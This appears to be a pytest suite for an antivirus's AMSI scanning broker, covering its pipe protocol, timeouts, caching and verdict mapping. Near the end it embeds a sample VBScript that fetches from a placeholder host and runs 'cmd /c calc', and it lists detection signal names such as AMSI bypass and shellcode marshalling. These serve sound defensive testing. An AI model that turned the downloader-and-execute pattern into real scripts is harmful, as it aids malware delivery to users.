"""AMSI Provider 用户态 broker 的管道协议与超时测试。"""

from __future__ import annotations

import ctypes
import os
import threading
import time
import uuid
from ctypes import wintypes as win

from dreamav.amsi import (
    FLAG_CONTENT_TRUNCATED,
    GENERIC_READ,
    GENERIC_WRITE,
    INVALID_HANDLE_VALUE,
    OPEN_EXISTING,
    RESPONSE,
    STATUS_DETECTED,
    STATUS_ERROR,
    STATUS_NOT_DETECTED,
    AmsiBroker,
    _kernel32,
    _read_exact,
    _write_exact,
    decode_response,
    encode_request_v1,
    engine_scanner,
    scan_via_pipe,
)


def _pipe() -> str:
    return rf"\\.\pipe\DreamAVAMSI-test-{uuid.uuid4().hex}"


def test_amsi_pipe_detects_and_passes_clean_content() -> None:
    broker = AmsiBroker(
        _pipe(),
        scanner=lambda data, _name: (
            (STATUS_DETECTED, 0.99, "test detection")
            if b"evil" in data else (STATUS_NOT_DETECTED, 0.01, "clean")
        ),
    )
    try:
        broker.start()
        detected = scan_via_pipe(b"Write-Host evil", "payload.ps1",
                                 pipe_name=broker.pipe_name)
        clean = scan_via_pipe(b"Get-Process", "clean.ps1",
                              pipe_name=broker.pipe_name)
        assert detected["detected"] is True
        assert detected["status"] == STATUS_DETECTED
        assert "test detection" in detected["reason"]
        assert clean["detected"] is False
        assert clean["status"] == STATUS_NOT_DETECTED
        status = broker.status()
        assert status["counts"]["scans"] == 2
        assert status["counts"]["detected"] == 1
    finally:
        broker.stop()
    assert broker.running is False


def test_amsi_scanner_timeout_does_not_block_as_detected() -> None:
    def slow(_data, _name):
        time.sleep(0.5)
        return STATUS_DETECTED, 1.0, "late"

    broker = AmsiBroker(_pipe(), scanner=slow, timeout_s=0.05)
    try:
        broker.start()
        response = scan_via_pipe(b"anything", "slow.ps1", pipe_name=broker.pipe_name,
                                 timeout_ms=2000)
        assert response["status"] == STATUS_ERROR
        assert response["detected"] is False
        assert "超时" in response["reason"]
    finally:
        broker.stop()


def test_engine_scanner_only_blocks_malicious() -> None:
    class FakeResult:
        def __init__(self, verdict, score=0.0, yara_hits=None):
            self.verdict = type("V", (), {"value": verdict})()
            self.score = score
            self.reasons = ["test"]
            self.yara_hits = list(yara_hits or [])

    class FakeEngine:
        def __init__(self, verdict, yara_hits=None):
            self.verdict = verdict
            self.yara_hits = yara_hits

        def scan_bytes(self, data, label, detached):
            assert detached is True
            assert label.startswith("amsi://")
            return FakeResult(self.verdict, 0.9, self.yara_hits)

    assert engine_scanner(lambda: FakeEngine("malicious"))(b"x", "a.ps1")[0] == STATUS_DETECTED
    assert engine_scanner(lambda: FakeEngine("suspicious"))(b"x", "a.ps1")[0] == STATUS_NOT_DETECTED
    assert engine_scanner(lambda: FakeEngine("error"))(b"x", "a.ps1")[0] == STATUS_ERROR
    assert engine_scanner(lambda: None)(b"x", "a.ps1")[0] == STATUS_ERROR
    high = [{"rule": "DreamAV_Test", "severity": "high"}]
    assert engine_scanner(lambda: FakeEngine("clean", high))(b"x", "a.ps1")[0] == STATUS_DETECTED
    assert engine_scanner(lambda: FakeEngine("clean", high),
                          block_yara_severity=None)(b"x", "a.ps1")[0] == STATUS_NOT_DETECTED


def test_amsi_concurrent_connections_do_not_serialize() -> None:
    arrived = threading.Event()
    lock = threading.Lock()
    active = 0

    def scanner(data, _name):
        nonlocal active
        with lock:
            active += 1
            if active >= 2:
                arrived.set()
        if not arrived.wait(1.0):
            return STATUS_NOT_DETECTED, 0.0, "serialized"
        return STATUS_DETECTED, 0.9, "parallel"

    broker = AmsiBroker(_pipe(), scanner=scanner, timeout_s=2.0)
    results: list[dict] = []

    def client(index: int) -> None:
        results.append(scan_via_pipe(f"payload-{index}".encode(), f"{index}.ps1",
                                     pipe_name=broker.pipe_name, timeout_ms=3000))

    try:
        broker.start()
        threads = [threading.Thread(target=client, args=(i,)) for i in range(2)]
        for thread in threads:
            thread.start()
        for thread in threads:
            thread.join(timeout=5.0)
        assert len(results) == 2
        assert all(item["detected"] for item in results)
        assert all(item["reason"] == "parallel" for item in results)
    finally:
        broker.stop()


def test_amsi_half_packet_client_does_not_block_other_requests() -> None:
    broker = AmsiBroker(
        _pipe(),
        scanner=lambda data, _name: (STATUS_NOT_DETECTED, 0.0, "clean"),
        client_timeout_s=0.3,
    )
    handle = None
    try:
        broker.start()
        # 直接连接管道并只发 4 字节半包，模拟恶意/卡死客户端。
        deadline = time.monotonic() + 2.0
        while time.monotonic() < deadline:
            if _kernel32.WaitNamedPipeW(broker.pipe_name, 100):
                handle = _kernel32.CreateFileW(
                    broker.pipe_name, GENERIC_READ | GENERIC_WRITE, 0, None,
                    OPEN_EXISTING, 0, None)
                if handle not in (INVALID_HANDLE_VALUE, 0, None):
                    break
        assert handle not in (INVALID_HANDLE_VALUE, 0, None)
        written = win.DWORD()
        chunk = ctypes.create_string_buffer(b"DAM1")
        assert _kernel32.WriteFile(handle, chunk, 4, ctypes.byref(written), None)
        started = time.monotonic()
        response = scan_via_pipe(b"Get-Process", "clean.ps1",
                                 pipe_name=broker.pipe_name, timeout_ms=2000)
        assert response["status"] == STATUS_NOT_DETECTED
        assert time.monotonic() - started < 1.0
    finally:
        if handle not in (INVALID_HANDLE_VALUE, 0, None):
            _kernel32.CloseHandle(handle)
        broker.stop()


def test_amsi_broker_can_restart_after_stop() -> None:
    broker = AmsiBroker(
        _pipe(),
        scanner=lambda data, _name: (
            (STATUS_DETECTED, 0.99, "evil") if b"evil" in data
            else (STATUS_NOT_DETECTED, 0.0, "clean")),
    )
    try:
        broker.start()
        assert scan_via_pipe(b"evil", "a.ps1", pipe_name=broker.pipe_name)["detected"]
        broker.stop()
        assert broker.running is False
        broker.start()
        assert scan_via_pipe(b"clean", "b.ps1", pipe_name=broker.pipe_name)["status"] == STATUS_NOT_DETECTED
        assert scan_via_pipe(b"evil", "a.ps1", pipe_name=broker.pipe_name)["detected"]
    finally:
        broker.stop()


def test_amsi_result_cache_and_error_not_cached() -> None:
    calls = {"n": 0}

    def scanner(data, _name):
        calls["n"] += 1
        if data.startswith(b"boom"):
            raise RuntimeError("scanner failed")
        if b"evil" in data:
            return STATUS_DETECTED, 0.9, "cached hit"
        return STATUS_NOT_DETECTED, 0.0, "cached clean"

    broker = AmsiBroker(_pipe(), scanner=scanner)
    try:
        broker.start()
        first = scan_via_pipe(b"Write-Host evil", "a.ps1", pipe_name=broker.pipe_name)
        second = scan_via_pipe(b"Write-Host evil", "a.ps1", pipe_name=broker.pipe_name)
        assert first["detected"] and second["detected"]
        assert calls["n"] == 1
        status = broker.status()
        assert status["counts"]["scans"] == 2
        assert status["counts"]["cache_hits"] == 1
        assert status["counts"]["detected"] == 2
        assert status["last_hit"]["reason"] == "cached hit"
        # ERROR 不缓存：两次都调用扫描器。
        assert scan_via_pipe(b"boom", "a.ps1", pipe_name=broker.pipe_name)["status"] == STATUS_ERROR
        assert scan_via_pipe(b"boom", "a.ps1", pipe_name=broker.pipe_name)["status"] == STATUS_ERROR
        assert calls["n"] == 3
    finally:
        broker.stop()


def test_engine_scanner_blocks_high_confidence_script_signals() -> None:
    class ScriptResult:
        def __init__(self, signals, score, verdict="suspicious"):
            self.verdict = type("V", (), {"value": verdict})()
            self.score = score
            self.reasons = ["script"]
            self.yara_hits = []
            self.script = {"score": score, "signals": list(signals), "kind": "ps1"}

    class ScriptEngine:
        def __init__(self, signals, score, verdict="suspicious"):
            self.result = ScriptResult(signals, score, verdict)

        def scan_bytes(self, data, label, detached):
            return self.result

    bypass = engine_scanner(lambda: ScriptEngine(["ps_amsi_bypass"], 0.24))
    assert bypass(b"x", "a.ps1")[0] == STATUS_DETECTED
    marshaled = engine_scanner(lambda: ScriptEngine(["ps_marshal_shellcode"], 0.36))
    assert marshaled(b"x", "a.ps1")[0] == STATUS_DETECTED
    combo = engine_scanner(lambda: ScriptEngine(["ps_download", "ps_iex", "ps_hidden"], 0.41))
    assert combo(b"x", "a.ps1")[0] == STATUS_DETECTED
    score = engine_scanner(lambda: ScriptEngine(["custom_a", "custom_b"], 0.55))
    assert score(b"x", "a.ps1")[0] == STATUS_DETECTED
    benign = engine_scanner(lambda: ScriptEngine(["ps_hidden"], 0.10))
    result = benign(b"x", "a.ps1")
    assert result[0] == STATUS_NOT_DETECTED


def _send_raw(payload: bytes, pipe: str, timeout_s: float = 2.0) -> tuple[bytes, int, int, bytes]:
    deadline = time.monotonic() + timeout_s
    handle = INVALID_HANDLE_VALUE
    while time.monotonic() < deadline:
        if _kernel32.WaitNamedPipeW(pipe, 100):
            handle = _kernel32.CreateFileW(
                pipe, GENERIC_READ | GENERIC_WRITE, 0, None, OPEN_EXISTING, 0, None)
            if handle not in (INVALID_HANDLE_VALUE, 0, None):
                break
        time.sleep(0.01)
    assert handle not in (INVALID_HANDLE_VALUE, 0, None)
    try:
        _write_exact(handle, payload)
        header = _read_exact(handle, RESPONSE.size, deadline + 2.0)
        magic, version, status, _score, reason_len = RESPONSE.unpack(header)
        body = _read_exact(handle, reason_len, deadline + 2.0) if reason_len else b""
        return magic, version, status, body
    finally:
        _kernel32.CloseHandle(handle)


def test_amsi_protocol_v2_metadata_and_event() -> None:
    events: list[dict] = []
    broker = AmsiBroker(
        _pipe(),
        scanner=lambda data, _name: (
            (STATUS_DETECTED, 0.91, "metadata hit") if b"evil" in data
            else (STATUS_NOT_DETECTED, 0.0, "clean")),
        on_event=events.append,
    )
    try:
        broker.start()
        session = 0x123456789ABCDEF0
        result = scan_via_pipe(
            b"Write-Host evil", "payload.ps1", pipe_name=broker.pipe_name,
            app_name="C:\\Windows\\System32\\WindowsPowerShell\\v1.0\\powershell.exe",
            flags=FLAG_CONTENT_TRUNCATED, session=session)
        assert result["detected"] is True
        assert result["protocol_version"] == 2
        scan_event = [e for e in events if e.get("action") == "scan"][-1]
        assert scan_event["app_name"].endswith("powershell.exe")
        assert scan_event["session"] == session
        assert scan_event["flags"] == FLAG_CONTENT_TRUNCATED
        assert scan_event["client_pid"] == os.getpid()
        status = broker.status()
        assert status["protocol_version"] == 2
        assert status["counts"]["truncated"] == 1
        last_hit = status["last_hit"]
        assert last_hit["app_name"].endswith("powershell.exe")
        assert last_hit["truncated"] is True
        assert last_hit["session"] == session
    finally:
        broker.stop()


def test_amsi_protocol_v1_remains_compatible() -> None:
    broker = AmsiBroker(
        _pipe(),
        scanner=lambda data, _name: (
            (STATUS_DETECTED, 0.8, "old provider hit") if b"evil" in data
            else (STATUS_NOT_DETECTED, 0.0, "clean")),
    )
    try:
        broker.start()
        magic, version, status, body = _send_raw(
            encode_request_v1(b"old evil", "legacy.ps1"), broker.pipe_name)
        assert magic == b"DAMR"
        assert version == 1
        assert status == STATUS_DETECTED
        assert b"old provider hit" in body
        decoded = decode_response(
            RESPONSE.pack(magic, version, status, 800, len(body)) + body,
            expected_version=1)
        assert decoded["detected"] is True
    finally:
        broker.stop()


def test_amsi_queue_saturation_fails_open() -> None:
    entered = threading.Event()
    gate = threading.Event()
    results: list[tuple[int, float, str]] = []

    def scanner(data, _name):
        if data == b"slow":
            entered.set()
            gate.wait(2.0)
            return STATUS_NOT_DETECTED, 0.0, "slow done"
        return STATUS_DETECTED, 0.9, "fast"

    broker = AmsiBroker(_pipe(), scanner=scanner, scan_workers=1,
                        scan_queue_limit=1, timeout_s=2.0)
    try:
        broker.start()
        worker = threading.Thread(
            target=lambda: results.append(broker.scan(b"slow", "slow.ps1")))
        worker.start()
        assert entered.wait(1.0)
        started = time.monotonic()
        status, _score, reason = broker.scan(b"second", "second.ps1")
        assert status == STATUS_ERROR
        assert "队列繁忙" in reason
        assert time.monotonic() - started < 0.5
        assert broker.status()["counts"]["saturated"] == 1
        gate.set()
        worker.join(timeout=2.0)
        assert results and results[0][0] == STATUS_NOT_DETECTED
        deadline = time.monotonic() + 1.0
        while broker.status()["pending_scans"] and time.monotonic() < deadline:
            time.sleep(0.01)
        assert broker.status()["pending_scans"] == 0
    finally:
        gate.set()
        broker.stop()


def test_amsi_queued_timeout_releases_pending_slot() -> None:
    entered = threading.Event()
    gate = threading.Event()
    results: list[tuple[int, float, str]] = []

    def scanner(data, _name):
        if data == b"slow":
            entered.set()
            gate.wait(2.0)
            return STATUS_NOT_DETECTED, 0.0, "slow done"
        return STATUS_NOT_DETECTED, 0.0, "fast"

    broker = AmsiBroker(_pipe(), scanner=scanner, scan_workers=1,
                        scan_queue_limit=2, timeout_s=0.12)
    try:
        broker.start()
        worker = threading.Thread(
            target=lambda: results.append(broker.scan(b"slow", "slow.ps1")))
        worker.start()
        assert entered.wait(1.0)
        status, _score, reason = broker.scan(b"queued", "queued.ps1")
        assert status == STATUS_ERROR
        assert "超时" in reason
        assert broker.status()["pending_scans"] == 1
        gate.set()
        worker.join(timeout=2.0)
        deadline = time.monotonic() + 1.0
        while broker.status()["pending_scans"] and time.monotonic() < deadline:
            time.sleep(0.01)
        assert broker.status()["pending_scans"] == 0
    finally:
        gate.set()
        broker.stop()


def test_amsi_cache_clear_forces_rescan() -> None:
    calls = {"n": 0}

    def scanner(_data, _name):
        calls["n"] += 1
        return STATUS_NOT_DETECTED, 0.0, "clean"

    broker = AmsiBroker(_pipe(), scanner=scanner)
    try:
        broker.start()
        assert broker.scan(b"same", "a.ps1")[0] == STATUS_NOT_DETECTED
        assert broker.scan(b"same", "a.ps1")[0] == STATUS_NOT_DETECTED
        assert calls["n"] == 1
        assert broker.clear_cache() == 1
        assert broker.scan(b"same", "a.ps1")[0] == STATUS_NOT_DETECTED
        assert calls["n"] == 2
    finally:
        broker.stop()


def test_engine_scanner_new_critical_signals_and_combos() -> None:
    class ScriptResult:
        def __init__(self, signals, score):
            self.verdict = type("V", (), {"value": "suspicious"})()
            self.score = score
            self.reasons = ["script"]
            self.yara_hits = []
            self.script = {"score": score, "signals": list(signals), "kind": "ps1"}

    class ScriptEngine:
        def __init__(self, signals, score):
            self.result = ScriptResult(signals, score)

        def scan_bytes(self, data, label, detached):
            return self.result

    for signal in ("file_association_hijack", "persist_wmi_event", "js_obfuscator_io"):
        scanner = engine_scanner(lambda s=signal: ScriptEngine([s], 0.24))
        assert scanner(b"x", "a.ps1")[0] == STATUS_DETECTED
    for signals in (["ps_frombase64", "ps_iex"],
                    ["vbs_shell_run", "http_object"],
                    ["schtasks_payload", "schtasks_system"]):
        scanner = engine_scanner(lambda sig=signals: ScriptEngine(sig, 0.30))
        assert scanner(b"x", "a.ps1")[0] == STATUS_DETECTED
    benign = engine_scanner(lambda: ScriptEngine(["ps_frombase64", "ps_hidden"], 0.10))
    assert benign(b"x", "a.ps1")[0] == STATUS_NOT_DETECTED


def test_engine_scanner_fallback_analyzes_vbs_without_script_field() -> None:
    class Result:
        verdict = type("V", (), {"value": "clean"})()
        score = 0.1
        reasons = []
        yara_hits = []

    class Engine:
        def scan_bytes(self, data, label, detached):
            return Result()

    payload = (
        b'Set sh = CreateObject("WScript.Shell")\r\n'
        b'Set http = CreateObject("MSXML2.XMLHTTP")\r\n'
        b'http.Open "GET", "http://example.invalid/payload", False\r\n'
        b'sh.Run "cmd /c calc", 0, False\r\n'
    )
    status, score, reason = engine_scanner(lambda: Engine())(payload, "Script Block")
    assert status == STATUS_DETECTED
    assert score >= 0.35
    assert "vbs" in reason.lower() or "vbs_shell_run" in reason


def test_engine_scanner_factory_failure_is_error() -> None:
    def broken_factory():
        raise RuntimeError("engine unavailable")

    status, _score, reason = engine_scanner(broken_factory)(b"x", "a.ps1")
    assert status == STATUS_ERROR
    assert "初始化失败" in reason
